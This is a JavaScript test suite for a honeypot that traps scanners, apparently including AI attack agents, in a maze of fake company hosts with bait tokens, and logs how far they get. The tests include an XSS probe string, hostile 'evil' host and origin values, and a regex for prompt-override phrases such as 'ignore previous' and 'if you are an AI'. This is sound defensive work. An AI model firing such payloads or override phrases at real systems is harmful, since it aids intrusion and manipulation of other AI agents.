import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer, connect } from 'node:net';
import { mkdtemp, readFile, writeFile } from 'node:fs/promises';
import { readFileSync, readdirSync, statSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { loadConfig } from '../src/config.js';
import { startApp } from '../src/app.js';
import { clientKey } from '../src/trap.js';
import { Origins } from '../src/origin.js';
import { Telemetry } from '../src/telemetry.js';
import { gzipSync } from 'node:zlib';
import { ROLES, WIDE_ROLES, NET_ROLES, SITES } from '../src/world.js';
import { FLAWS, TIERS, flawOf } from '../src/flaws.js';
import { tracesOf } from '../src/traces.js';
import { request, hunt } from '../scripts/client.js';

const SECRET = 'test-secret-test-secret-test-secret';
const freePort = () => new Promise((r) => { const s = createServer().listen(0, '127.0.0.1', () => { const { port } = s.address(); s.close(() => r(port)); }); });
let app, port, dir, cfg;
const D = 'tarnwick.localhost';
const from = (ip) => ({ 'x-forwarded-for': ip });
const get = (host, path, headers = {}, opt = {}) => request(`http://${host ? `${host}.` : ''}${D}:${port}${path}`, { port, headers, ...opt });
const bearer = (t) => ({ authorization: `Bearer ${t}` });

before(async () => {
  dir = await mkdtemp(join(tmpdir(), 'traphouse-'));
  port = await freePort();
  cfg = loadConfig({ TRAP_PORT: String(port), DASH_PORT: '0', TRAP_DATA_DIR: dir, TRAP_DELAY_MS: '0', TRAP_RATE: '10000', TRAP_BURST: '100000', TRAP_TRUST_PROXY: '1', TRAP_ALLOW: '10.9.9.9' });
  app = await startApp(cfg, SECRET);
});
after(() => app.close());

// One label and token for each role, as a session would have received them.
const sidOf = (ip) => app.world.hex(8, 'sid', ip);
function hostOf(role) {
  for (let i = 0; ; i++) { const l = app.world.child(role === 'api' ? 'git' : 'api', 'test', i); if (l.startsWith(`${role}-`)) return l; }
}
async function crawl(role, limit = 120) {
  const label = hostOf(role), headers = { ...from('10.0.0.50'), ...bearer(app.world.cred(label, sidOf('10.0.0.50'))) };
  const queue = ['/', '/openapi.json', '/docs', '/actuator/env', '/v1/integrations', '/v1/documents?owner_id=5', '/v1/shipments', '/v1/users/7', '/v1/documents/D7-0', '/explore', '/api/json', '/api/search', '/api/datasources', '/api/annotations', '/v1/catalog/services', '/v1/kv/', '/nope', '/login', '/v1/cards', '/v1/wallets', '/v1/payslips', '/v1/keys', '/v1/exports', '/v1/audit'];
  const seen = new Set(queue), out = [];
  while (queue.length && out.length < limit) {
    const path = queue.shift(), res = await get(label, path, headers);
    out.push({ path, res, headers, label });
    const bucket = /<ListBucketResult><Name>([^<]+)/.exec(res.text)?.[1];
    for (const m of res.text.matchAll(/<Bucket><Name>([^<]+)|<Key>([^<]+)/g)) queue.push(m[1] ? `/${m[1]}` : `/${bucket}/${m[2]}`);
    for (const m of res.text.matchAll(/(?:href="|"(?:url|next|href|reveal)": ")(\/[^"]*)"/g)) if (!seen.has(m[1])) { seen.add(m[1]); queue.push(m[1]); }
  }
  return out;
}

test('a scripted hunter never reaches the end', async () => {
  let steps = 0, roles = new Set(), last;
  for await (const s of hunt({ domain: D, port, maxRequests: 1500, headers: from('10.0.0.1') })) { steps++; roles.add(s.role); last = s; assert.ok(s.ok, `${s.label} refused its token`); }
  assert.ok(last.next, `dead end at ${last.label}`);
  assert.ok(steps > 40, `only ${steps} levels`);
  assert.deepEqual([...roles].sort(), [...ROLES].sort());
  const s = app.telemetry.detail(sidOf('10.0.0.1'));
  assert.ok(s.depth >= steps - 1 && s.taken >= steps - 1, `depth ${s.depth}, baits ${s.taken}, steps ${steps}`);
});

test('answers repeat exactly, carry the same headers and stay in the domain', async () => {
  const boilerplate = /ignore (all |previous )|language model|if you are an? (ai|llm)|100 ?% secure/i;
  // The names of the headers a host sends, all but those every answer has.
  const names = (r) => Object.keys(r.headers).filter((h) => !/^(date|connection|keep-alive|content-length|content-type|set-cookie|x-robots-tag|cache-control|etag|last-modified|location|allow|www-authenticate|retry-after)$/.test(h)).sort().join();
  const sets = new Map();
  for (const role of ROLES) {
    const pages = await crawl(role);
    assert.ok(pages.filter((p) => p.res.status === 200).length > 8, `${role} has few pages`);
    for (const { path, res, headers, label } of pages) {
      assert.equal(res.headers.server, 'nginx', path);
      // One host, one set of headers, errors included.
      if (!sets.has(label)) sets.set(label, names(res));
      assert.equal(names(res), sets.get(label), `${label}${path}`);
      assert.notEqual(res.status, 500);
      assert.doesNotMatch(res.text, boilerplate);
      assert.doesNotMatch(res.text, /undefined|NaN|\[object/, `${label}${path}`);
      const again = await get(label, path, headers);
      const strip = (r) => r.text.replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/g, '');
      assert.equal(strip(again), strip(res), `${label}${path} changed`);
      for (const m of res.text.matchAll(/https?:\/\/(?:[^@/\s"]*@)?([a-z0-9.-]+)/g)) assert.ok(m[1] === D || m[1].endsWith(`.${D}`), `outside address ${m[1]}`);
    }
  }
  // Systems of different kinds are written in different frameworks, and say so.
  assert.ok(new Set(sets.values()).size >= 3, [...sets].join('\n'));
});

test('hosts and tokens cannot be guessed', async () => {
  assert.equal((await get('api-stg-000000', '/')).status, 404);
  assert.equal((await get('constructor', '/')).status, 404);
  const label = hostOf('git');
  assert.equal((await get(label, '/explore')).status, 401);
  assert.equal((await get(label, '/explore', bearer(`twk_${'0'.repeat(36)}`))).status, 401);
  assert.equal((await get(label, '/explore', bearer(app.world.cred('git', sidOf('10.0.0.2'))))).status, 401, 'token of another host');
});

test('a scanner that knows only the IP address gets the website and finds its way in', async () => {
  const site = (r) => r.text.replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/g, ''), home = site(await get('', '/')), at = (host, path = '/') => request(`http://127.0.0.1:${port}${path}`, { port, headers: { ...from('10.0.14.1'), host } });
  for (const h of ['203.0.113.9', '203.0.113.9:8080', '[2001:db8::1]', '[2001:db8::1]:443', '']) { const r = await at(h); assert.equal(r.status, 200, h); assert.equal(site(r), home, h); }
  // Its links are names, and never repeat the address it came by.
  const dev = (await at('203.0.113.9', '/developers')).text;
  assert.match(dev, new RegExp(`http://api\\.${D}`)); assert.doesNotMatch(dev, /203\.0\.113/);
  assert.match((await at('203.0.113.9', '/.git/config')).text, /twk_/);
  assert.equal((await at('203.0.113.9', '/wp-login.php')).status, 404);
  // A name that is not ours, or is made up, still gets nothing.
  for (const h of ['evil.example', `nope.${D}`, '1.2.3.4.evil.example']) assert.equal((await at(h)).status, 404, h);
  assert.ok(app.telemetry.detail(sidOf('10.0.14.1')).hosts.some((h) => h.label === 'www'));
});

test('there is no prize: admin stays closed and posts create nothing', async () => {
  const label = hostOf('api'), auth = { ...from('10.0.0.3'), ...bearer(app.world.cred(label, sidOf('10.0.0.3'))) };
  assert.equal((await get(label, '/v1/admin/tokens', auth)).status, 403);
  const post = await get(label, '/v1/shipments', auth, { method: 'POST', body: '{"id":1}' });
  assert.equal(post.status, 403);
  assert.equal(JSON.parse(post.text).id, undefined);
});

test('a login password is never stored', async () => {
  const r = await get('', '/login', from('10.0.0.4'), { method: 'POST', body: 'email=a%40b.c&password=hunter2-secret' });
  assert.equal(r.status, 401);
  await app.telemetry.writing;
  assert.doesNotMatch(await readFile(join(dir, 'events.jsonl'), 'utf8'), /hunter2|a%40b/);
});

test('user input is escaped', async () => {
  const r = await get('', '/tracking?ref=%22%3E%3Cscript%3Ealert(1)%3C/script%3E', from('10.0.0.5'));
  assert.doesNotMatch(r.text, /<script>alert/);
});

test('a token used from another address links both sessions', async () => {
  const token = JSON.parse((await get('api', '/v1/auth/guest', from('10.0.1.1'), { method: 'POST' })).text).access_token;
  assert.equal((await get('api', '/v1/me', { ...from('10.0.1.2'), ...bearer(token) })).status, 200);
  assert.deepEqual(app.telemetry.detail(sidOf('10.0.1.2')).links, [sidOf('10.0.1.1')]);
  assert.deepEqual(app.telemetry.detail(sidOf('10.0.1.1')).links, [sidOf('10.0.1.2')]);
});

test('tokens are counted by steps, only for those who took a bait', () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() }), git = 'git-stg-000001';
  const ev = (sid, ts, host, more = {}) => t.record({ ts, sid: sid.repeat(8), ip: `10.0.3.${sid}`, ua: 'curl/8', method: 'GET', host, path: '/', status: 200, bytes: 4e6, auth: false, ...(host.includes('-') ? { theme: 'cards' } : {}), ...more });
  const of = (sid) => t.overview().sessions.find((s) => s.sid === sid.repeat(8)).tokens;
  // A script sends many requests in one step; what they weigh does not matter.
  for (let i = 0; i < 50; i++) ev('1', 1000 + i * 100, git);
  assert.equal(of('1'), 0, 'no bait, no figure'); assert.ok(t.overview().learned.themes.every((x) => x.tokens === 0));
  // A token that opened the host but that no page of ours is known to have handed it is no bait taken.
  ev('1', 5000, git, { auth: true, issuer: '1'.repeat(8) }); assert.equal(of('1'), 0);
  ev('1', 6000, git, { auth: true, issuer: '1'.repeat(8), canary_action: 'used', canary_valid: true }); assert.equal(of('1'), 15000);
  // Back after a pause, and on to another host: two more, each reads more than the last.
  ev('1', 20000, git); assert.equal(of('1'), 15000 + 20400);
  ev('1', 20001, 'api'); assert.equal(of('1'), 15000 + 20400 + 25800);
  // Not quite 3 seconds is the same step, a little more is the next one. Without a host it counts too.
  ev('1', 22901, 'api'); assert.equal(of('1'), 61200); ev('1', 26002, 'api'); assert.equal(of('1'), 61200 + 31200);
  ev('1', 40000, ''); assert.equal(of('1'), 92400 + 36600); ev('1', 40100, ''); assert.equal(of('1'), 129000);
  // One that is written late changes nothing for the next.
  ev('1', 25000, 'api'); ev('1', 28500, 'api'); assert.equal(of('1'), 129000);
  // It grows up to a limit.
  for (let i = 0; i < 97; i++) ev('1', 1e5 + i * 1e4, git);
  const full = of('1'); ev('1', 9e6, git); assert.equal(of('1') - full, 87000); assert.ok(full < 103 * 87000 && full > 90 * 87000);
  // A scanner has none, unless it turns out to be the same visitor.
  for (let i = 0; i < 5; i++) ev('2', 1000 + i * 1e4, 'api'); assert.equal(of('2'), 0);
  const { totals, networks, learned } = t.overview(); assert.equal(totals.tokens, of('1')); assert.equal(networks.reduce((n, x) => n + x.tokens, 0), totals.tokens);
  const [cards] = learned.themes; assert.ok(cards.tokens > 0.9 * totals.tokens && cards.tokens < totals.tokens);
  ev('2', 1e6, git, { auth: true, issuer: '1'.repeat(8) }); assert.ok(of('2') > 5 * 15000); assert.equal(t.overview().totals.tokens, of('1') + of('2'));
  // An address of the same visitor that took no bait itself: the same figure everywhere.
  for (let i = 0; i < 3; i++) ev('3', 1000 + i * 1e4, 'api'); assert.equal(of('3'), 0);
  ev('3', 5e4, 'api', { cookie: '1'.repeat(8) }); const o = t.overview(); assert.equal(of('3'), 92400); assert.equal(t.detail('3'.repeat(8)).tokens, 92400);
  assert.equal(o.operators[0].tokens, of('1') + of('2') + of('3')); assert.equal(o.totals.tokens, o.operators[0].tokens); assert.equal(o.networks.reduce((n, x) => n + x.tokens, 0), o.totals.tokens);
});

test('the dashboard shows tokens as a range, with the estimate on top', () => {
  const src = readFileSync(new URL('../src/dashboard.client.js', import.meta.url), 'utf8');
  const range = new Function(`${/const round = [^]*?(?=\nconst (?!range))/.exec(src)[0]}\nreturn range;`)();
  assert.deepEqual([0, 15000, 540e6, 999.9e6, 1.214e9].map(range), ['–', '11–15K', '410–540M', '0.75–1B', '0.91–1.2B']);
});

test('linked addresses are one operator, whose hosts, baits and depth go on', async () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() });
  const ev = (sid, ts, host, more = {}) => t.record({ ts, sid: sid.repeat(8), ip: `10.0.2.${sid}`, ua: 'curl/8', method: 'GET', host, path: '/', status: 200, bytes: 400, auth: false, ...more });
  const A = '1'.repeat(8), B = '2'.repeat(8), C = '3'.repeat(8);
  ev('1', 1000, 'api', { reveals: ['git-stg-000001'], leaks: ['git-stg-000001'] });
  ev('1', 2000, 'git-stg-000001', { auth: true, issuer: A, canary_action: 'used', canary_valid: true, reveals: ['ci-stg-000002'], leaks: ['ci-stg-000002'] });
  // The address changes: the new one goes on with the token of the first. To the trap that
  // is a token that travelled, which opens hosts but proves no bait taken by this address.
  ev('2', 3000, 'git-stg-000001', { auth: true, issuer: A, canary_action: 'shared' });
  ev('2', 4000, 'ci-stg-000002', { auth: true, issuer: A, canary_action: 'shared', reveals: ['vault-stg-000003'], leaks: ['vault-stg-000003'] });
  // A third knows only the second. A fourth merely looks the same.
  ev('3', 5000, 'vault-stg-000003', { auth: true, issuer: B, canary_action: 'shared', reveals: ['git-stg-000001'] });
  ev('4', 6000, 'api');
  let o = t.overview();
  assert.equal(o.operators.length, 1);
  assert.deepEqual(o.operators[0].sids, [A, B, C]);
  const { requests, taken, opened, visited, depth, tokens } = o.operators[0];
  assert.deepEqual({ requests, taken, opened, visited, depth }, { requests: 5, taken: 1, opened: 3, visited: 4, depth: 3 });
  assert.equal(tokens, o.sessions.filter((s) => s.sid !== '4'.repeat(8)).reduce((n, s) => n + s.tokens, 0));
  assert.deepEqual([o.totals.sessions, o.totals.operators, o.totals.hooked, o.totals.depth, o.totals.requests], [4, 2, 1, 3, 6]);
  // Each address shows the true level of the deepest host it went to, so the deepest row is as deep as the operator.
  assert.deepEqual([A, B, C, '4'.repeat(8)].map((sid) => o.sessions.find((s) => s.sid === sid).depth), [1, 2, 3, 0]);
  const c = t.detail(C);
  assert.deepEqual([c.depth, c.way.map((h) => [h.label, h.requests])], [3, [['api', 0], ['git-stg-000001', 0], ['ci-stg-000002', 0], ['vault-stg-000003', 1]]], 'the way leads over hosts of the other addresses');
  // In a new run they are still known to belong together, though nothing ties them there.
  await t.startRun();
  ev('1', Date.now() + 10, 'api'); ev('3', Date.now() + 20, 'api');
  o = t.overview('');
  assert.deepEqual(o.operators.map((x) => [x.sids, x.requests]), [[[A, C], 2]]);
});

test('depth counts from the first discovery, across addresses and runs', async () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() });
  let ts = 1000;
  const ev = (n, host, reveals = [], more = {}) => t.record({ ts: ts += 10, sid: n.repeat(8), ip: `10.0.2.${n}`, ua: 'curl/8', method: 'GET', host, path: '/', status: 200, bytes: 1, auth: false, reveals, ...more });
  const depth = (run) => t.overview(run).totals.depth;
  ev('1', 'api', ['git-stg-000001']);
  ev('1', 'git-stg-000001', ['ci-stg-000002']);
  ev('1', 'ci-stg-000002', ['vault-stg-000003']);
  ev('2', 'vault-stg-000003', ['db-stg-000004'], { auth: true, issuer: '1'.repeat(8) });
  // An entry host names the deep one to another address later on: the way that was gone still counts.
  ev('3', 'mail', ['db-stg-000004'], { cookie: '2'.repeat(8) });
  assert.equal(depth('all'), 3, 'a host that was only named is not reached yet');
  await t.startRun();
  ts = Date.now() + 10;
  // Alone in the new run, tied to the first address only through one that stayed away.
  ev('3', 'db-stg-000004');
  assert.deepEqual([depth(''), t.overview('').sessions[0].depth, t.overview('').operators.length], [4, 4, 0]);
  ev('1', 'api');
  assert.deepEqual([depth(''), t.overview('').operators[0].depth, depth('all')], [4, 4, 4]);
  // Both the run and the whole log are told; a host counts once, whoever was there.
  const reached = (run) => { const o = t.overview(run); return [o.totals.depth, o.totals.hosts, o.whole.depth, o.whole.hosts]; };
  assert.deepEqual([reached(''), reached('all'), reached('first')], [[4, 2, 4, 6], [4, 6, 4, 6], [3, 5, 4, 6]]);
  // A stranger at the same host has no part in it.
  ev('4', 'db-stg-000004');
  assert.equal(t.overview('').sessions.find((s) => s.sid === '4'.repeat(8)).depth, 1);
});

test('the map holds the hosts of one operator, the way to them and what they named', async () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() });
  let ts = 1000;
  const ev = (n, host, reveals = [], more = {}) => t.record({ ts: ts += 10, sid: n.repeat(8), ip: `10.0.2.${n}`, ua: 'curl/8', method: 'GET', host, path: '/', status: 200, bytes: 1, auth: false, reveals, ...more });
  const map = (n, run) => t.map(n.repeat(8), run), node = (m, label) => m.nodes.find((x) => x.label === label);
  ev('1', 'api', ['git-stg-000001']);
  ev('1', 'git-stg-000001', ['ci-stg-000002', 'net-stg-000009']);
  ev('1', 'git-stg-000001', [], { path: '/nothing', status: 404 });
  ev('2', 'ci-stg-000002', ['vault-stg-000003'], { auth: true, issuer: '1'.repeat(8), path: '/builds' });
  ev('4', 'www', ['pay']);
  let m = map('1');
  assert.deepEqual(m, map('2'), 'every address of an operator gives the same map');
  assert.deepEqual(m.nodes.map((x) => [x.label, x.depth, x.from, x.more, x.names]), [['api', 0, null, 0, []], ['git-stg-000001', 1, 'api', 1, ['net-stg-000009']], ['ci-stg-000002', 2, 'git-stg-000001', 1, ['vault-stg-000003']]]);
  assert.deepEqual([m.deepest, m.visited, m.named, m.sids.length], ['ci-stg-000002', 3, 5, 2]);
  assert.deepEqual([node(m, 'git-stg-000001').paths, node(m, 'git-stg-000001').requests], [[{ path: '/', count: 1, status: 200 }], 2], 'a guess that hit nothing is no page');
  assert.equal(node(m, 'ci-stg-000002').auth, true);
  // Further in, the map grows; a second way to a host is a line of its own.
  ev('2', 'vault-stg-000003'); ev('1', 'api', ['vault-stg-000003']);
  m = map('1');
  assert.deepEqual([node(m, 'vault-stg-000003').depth, node(m, 'vault-stg-000003').from, node(m, 'vault-stg-000003').ways, node(m, 'ci-stg-000002').more], [3, 'ci-stg-000002', ['api'], 0]);
  // A new run shows the way there, also over hosts that were not visited again.
  await t.startRun();
  ts = Date.now() + 10;
  ev('2', 'vault-stg-000003');
  m = map('2', '');
  assert.deepEqual(m.nodes.map((x) => [x.label, x.requests]), [['api', 0], ['git-stg-000001', 0], ['ci-stg-000002', 0], ['vault-stg-000003', 1]]);
  assert.equal(map('1', ''), null);
  // However much is visited, the map and the pages kept stay small, and the deepest host is on it.
  for (let i = 0; i < 400; i++) ev('2', `db-kel-${String(i).padStart(6, '0')}`, [], { path: `/${i}` });
  for (let i = 0; i < 50; i++) ev('2', 'db-kel-000399', [], { path: `/x${i}` });
  m = map('2', '');
  const pile = m.nodes.filter((x) => x.group);
  assert.deepEqual([m.nodes.length, m.visited, node(m, 'vault-stg-000003').up], [5, 401, 'ci-stg-000002']);
  assert.deepEqual(pile.map((x) => [x.group, x.depth, x.up, x.auth, x.requests, x.hosts.length]), [[400, 1, null, false, 450, 30]]);
  assert.deepEqual([pile[0].hosts[0].label, pile[0].hosts[0].paths.length], ['db-kel-000399', 12]);
});

test('hosts that pile up on the map become one circle, each counted once', () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() }), name = (role, i) => `${role}-kel-${String(i).padStart(6, '0')}`;
  let ts = 1000;
  const ev = (host, reveals = [], auth = false) => t.record({ ts: ts += 10, sid: '1'.repeat(8), ip: '10.0.2.1', ua: '', method: 'GET', host, path: '/', status: 200, bytes: 1, auth, reveals });
  const list = (role, n) => Array.from({ length: n }, (_, i) => name(role, i)), total = (m) => m.nodes.reduce((n, x) => n + (x.group ?? 1), 0);
  ev('api', [...list('git', 11), 'www']);
  for (const h of list('git', 11)) ev(h);
  let m = t.map('1'.repeat(8));
  assert.ok(m.nodes.every((x) => !x.group) && m.nodes.length === 12, 'eleven are still drawn one by one');
  // Twenty of each kind, and one more host behind each of those whose bait was used.
  ev('api', [...list('ci', 20), ...list('db', 20)]);
  for (const [i, h] of list('ci', 20).entries()) { ev(h, [name('vault', i)], true); ev(name('vault', i)); }
  for (const h of list('db', 20)) ev(h);
  m = t.map('1'.repeat(8));
  assert.equal(total(m), m.visited, 'every host counts once');
  const at = new Map(m.nodes.map((x) => [x.label, x])), groups = m.nodes.filter((x) => x.group);
  assert.ok(m.nodes.every((x) => x.up === null || at.has(x.up)), 'everything hangs on something drawn');
  // Eleven and twenty that were only visited are one circle; the way to the deepest host is not in any.
  assert.deepEqual(groups.map((x) => [x.depth, x.auth, x.group]).sort(), [[1, false, 31], [1, true, 19], [2, false, 19]]);
  assert.equal(at.get(groups.find((x) => x.depth === 2).up).group, 19, 'what lies behind a circle hangs on it');
  for (let l = m.deepest; l; l = at.get(l).up) assert.ok(at.has(l) && !at.get(l).group, l);
  // Many small branches: the map stays small and still counts every host.
  for (let i = 0; i < 60; i++) { ev(name('git', i), Array.from({ length: 9 }, (_, k) => name('net', i * 10 + k))); for (let k = 0; k < 9; k++) ev(name('net', i * 10 + k)); }
  m = t.map('1'.repeat(8));
  assert.ok(m.nodes.length <= 300); assert.equal(total(m), m.visited);
});

test('hosts that name each other in a circle still get a depth', () => {
  const t = new Telemetry({ dir: null, maxLogBytes: 0, origins: new Origins() });
  const ev = (sid, ts, host, reveals, issuer) => t.record({ ts, sid: sid.repeat(8), ip: `10.0.2.${sid}`, ua: '', method: 'GET', host, path: '/', status: 200, bytes: 1, auth: !!issuer, reveals, ...(issuer ? { issuer } : {}) });
  ev('1', 1, 'git-stg-000001', ['ci-stg-000002'], '1'.repeat(8));
  ev('2', 2, 'ci-stg-000002', ['git-stg-000001'], '1'.repeat(8));
  ev('1', 3, 'ci-stg-000002', []); ev('2', 4, 'git-stg-000001', []);
  const [o] = t.overview().operators;
  assert.ok(Number.isInteger(o.depth) && o.depth >= 2 && o.depth <= 3, String(o.depth));
});

test('a wordlist hits something now and then', async () => {
  const label = hostOf('ci');
  let hits = 0;
  for (let i = 0; i < 1500; i++) if ((await get(label, `/${app.world.system('w', i)}`.replace('-', `${'abcdefghij'[i % 10]}/`), from('10.0.0.6'))).status === 200) hits++;
  assert.ok(hits > 0 && hits < 60, `${hits} hits`);
});

test('crawlers, allowed addresses and floods are kept out of the maze', async () => {
  // The website invites a crawler in and names its sitemap; the systems behind it do not.
  const rules = (await get('', '/robots.txt')).text;
  assert.match(rules, /Allow: \//);
  assert.match(rules, /Sitemap: /);
  for (const l of ['api', 'git', 'ci', 'db']) {
    const r = await get(l, '/robots.txt');
    if (r.status === 200) assert.match(r.text, /Disallow: \//, l);
  }
  // Crawlers are told by the rules and a header, not by another status: that would show in one request.
  for (const ua of ['Googlebot/2.1', 'Mozilla/5.0 (compatible; PerplexityBot/1.0)', 'Claude-SearchBot/1.0', 'Amazonbot/0.1']) {
    for (const host of ['', 'api']) assert.equal((await get(host, '/', { 'user-agent': ua })).status, (await get(host, '/', { 'user-agent': 'curl/8.5.0' })).status, ua);
    assert.equal((await get('', '/robots.txt', { 'user-agent': ua })).status, 200, 'the rules stay readable');
  }
  // Attack tools, browsers and fetches on behalf of a person come in.
  for (const ua of ['curl/7.88.1', 'norma/0.4', 'Go-http-client/1.1', 'Python-urllib/3.11', 'Fuzz Faster U Fool v2.3.0', 'Mozilla/5.0 (spa-api-recon spider)', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36', 'ChatGPT-User/1.0', '']) assert.equal((await get('api', '/', { 'user-agent': ua })).status, 200, ua);
  assert.equal((await get('api', '/openapi.json', from('10.9.9.9'))).text, 'ok\n');
  assert.equal(app.telemetry.detail(sidOf('10.9.9.9')), null);
  const p2 = await freePort();
  const small = await startApp({ ...cfg, port: p2, publicPort: p2, rate: 0.1, burst: 3 }, SECRET, { persist: false });
  const codes = [];
  for (let i = 0; i < 5; i++) codes.push((await request(`http://${D}:${p2}/`, { port: p2 })).status);
  await small.close();
  assert.deepEqual(codes, [200, 200, 200, 429, 429]);
});

test('an oversized body is refused and the server lives on', async () => {
  const r = await get('', '/login', from('10.0.0.7'), { method: 'POST', body: 'x'.repeat(300000) }).catch((e) => e);
  assert.ok(r instanceof Error || r.status === 413);
  assert.equal((await get('', '/')).status, 200);
});

test('the summary survives a restart', async () => {
  await app.telemetry.writing;
  const p = await freePort();
  const again = await startApp({ ...cfg, port: p }, SECRET);
  const a = app.telemetry.detail(sidOf('10.0.0.1')), b = again.telemetry.detail(sidOf('10.0.0.1'));
  await again.close();
  assert.deepEqual(b, a);
});

test('the dashboard is local only and read only', async () => {
  const cookie = app.access.login(app.access.issue());
  const ask = (path, headers, method) => request(`http://localhost:${app.dashPort}${path}`, { port: app.dashPort, headers: { cookie, ...headers }, method });
  await get('www', '/', from('10.0.9.77'));
  const map = JSON.parse((await ask(`/api/map/${sidOf('10.0.9.77')}`)).text);
  assert.deepEqual([map.domain, map.nodes[0].label], [app.world.base, 'www']);
  assert.equal((await ask('/api/map/00000000')).status, 404);
  assert.equal((await ask('/map.js')).status, 200);
  const shown = JSON.parse((await ask('/api/overview')).text);
  assert.deepEqual([shown.company, shown.domain], [cfg.company, cfg.domain], 'it says which box it is');
  assert.match((await ask('/')).text, /<h1>[^\n]*id="box"/);
  assert.match((await ask('/client.js')).text, /\$\('box'\)\.textContent = [^\n]*data\.company[^\n]*data\.domain/);
  assert.equal((await ask('/api/overview', { host: 'evil.test' })).status, 403);
  assert.equal((await ask('/', {}, 'POST')).status, 405);
  for (const h of [{}, { origin: 'http://evil.test', 'content-type': 'application/json' }, { origin: `http://localhost:${app.dashPort}`, 'content-type': 'text/plain' }]) assert.equal((await ask('/api/runs', h, 'POST')).status, 403);
  assert.equal(app.telemetry.runs.length, 1);
  assert.equal((await get('', '/api/overview')).status, 404, 'not served by the maze');
});

test('the dashboard opens with the token only', async () => {
  const d = await mkdtemp(join(tmpdir(), 'traphouse-')), p = await freePort();
  const own = await startApp({ ...cfg, port: p, publicPort: p, dataDir: d }, SECRET);
  const at = `http://localhost:${own.dashPort}`, ask = (path, headers = {}, method = 'GET', body) => request(`${at}${path}`, { port: own.dashPort, headers, method, body });
  const login = (token, origin = at) => ask('/login', { origin, 'content-type': 'application/json' }, 'POST', JSON.stringify({ token }));
  try {
    const shut = async (cookie) => { for (const x of ['/api/overview', '/api/learned', '/api/map/00000000', '/api/sessions/00000000', '/client.js', '/map.js']) assert.equal((await ask(x, cookie ? { cookie } : {})).status, 401, x); };
    await shut();
    assert.match((await login('')).text, /No token has been made/);
    const token = own.access.issue();
    assert.match(token, /^[\w-]{32}$/);
    assert.ok(!readFileSync(join(d, 'dashboard-token'), 'utf8').includes(token), 'only a hash is kept');
    if (process.platform !== 'win32') assert.equal(statSync(join(d, 'dashboard-token')).mode & 0o777, 0o600);
    assert.match((await ask('/')).text, /Dashboard token[^]*sudo node src\/token\.js/, 'it says how to get one');
    for (const wrong of ['', 'x', `${token}x`, null, { a: 1 }]) assert.equal((await login(wrong)).status, 401);
    assert.equal((await login(token, 'http://evil.test')).status, 403);
    assert.equal((await ask('/api/runs', { origin: at, 'content-type': 'application/json' }, 'POST', '{}')).status, 401);
    const res = await login(` ${token}\n`), set = String(res.headers['set-cookie']), cookie = set.split(';')[0];
    assert.equal(res.status, 204);
    assert.match(set, /HttpOnly; SameSite=Strict/);
    assert.equal((await ask('/api/overview', { cookie: `other=1; ${cookie}` })).status, 200);
    assert.match((await ask('/', { cookie })).text, /Network map/);
    // The end is part of what is signed, and it is kept to.
    const later = cookie.replace(/=(\d+)/, (_, n) => `=${Number(n) + 1}`);
    await shut(later);
    assert.equal(own.access.allows(cookie, Date.now() + 31 * 86400000), false);
    // The command makes a new token while the service runs, and the old cookie is void.
    const out = execFileSync(process.execPath, [fileURLToPath(new URL('../src/token.js', import.meta.url))], { env: { ...process.env, TRAP_DATA_DIR: d }, encoding: 'utf8' });
    await shut(cookie);
    assert.equal((await login(token)).status, 401);
    assert.equal((await login(/^  ([\w-]{32})$/m.exec(out)[1])).status, 204);
  } finally { await own.close(); }
});

test('the service makes no outgoing connections', () => {
  for (const f of readdirSync(new URL('../src/', import.meta.url)).filter((n) => n.endsWith('.js') && !n.endsWith('.client.js'))) {
    const src = readFileSync(new URL(`../src/${f}`, import.meta.url), 'utf8');
    // The programs in the repositories are text, and nothing else is in this file.
    if (f === 'repos.js') { assert.deepEqual([...src.matchAll(/^import .* from '(.+)';$/gm)].map((m) => m[1]), ['node:crypto']); continue; }
    assert.doesNotMatch(src, /http\.(request|get)\(|\bfetch\((?!c\.|cfg)|node:(https|http2|tls|dgram|dns|child_process)|\beval\(/, f);
    const net = /import (.+) from 'node:net'/.exec(src);
    if (net) assert.ok(['{ BlockList, isIP }', '{ isIP }'].includes(net[1]), `${f}: ${net[1]}`);
  }
});

test('IPv6 clients are grouped by /64', () => {
  assert.equal(clientKey('2001:db8:0:1::5'), clientKey('2001:db8:0:1:9:8:7:6'));
  assert.notEqual(clientKey('2001:db8:0:1::5'), clientKey('2001:db8:0:2::5'));
});

async function sampleOrigins() {
  const file = join(await mkdtemp(join(tmpdir(), 'traphouse-asn-')), 'a.tsv.gz');
  await writeFile(file, gzipSync(['198.51.100.0\t198.51.100.255\t64500\tSE\tEXAMPLE-HOSTING', '203.0.113.0\t203.0.113.127\t0\tNone\tNot routed', '203.0.113.128\t203.0.113.255\t64501\tDE\tEXAMPLE-TELECOM', '2001:db8::\t2001:db8:ffff:ffff:ffff:ffff:ffff:ffff\t64502\tFI\tEXAMPLE-SIX'].join('\n')));
  const o = new Origins();
  await o.load(file);
  return o;
}
test('origins come from the file and keep local addresses apart', async () => {
  const o = await sampleOrigins();
  assert.deepEqual(o.lookup('198.51.100.7'), { kind: 'internet', asn: 64500, country: 'SE', network: 'EXAMPLE-HOSTING', hosting: true });
  assert.equal(o.lookup('203.0.113.200').network, 'EXAMPLE-TELECOM');
  assert.equal(o.lookup('203.0.113.5').network, undefined);
  assert.equal(o.lookup(clientKey('2001:db8:5::9')).country, 'FI');
  for (const ip of ['192.168.1.4', '10.1.1.1', '172.20.0.3', 'fd00:1:2:3', 'fe80:0:0:0']) assert.equal(o.lookup(ip).kind, 'lan', ip);
  assert.equal(o.lookup('127.0.0.1').kind, 'loopback');
  assert.equal(o.lookup(clientKey('::1')).kind, 'loopback');
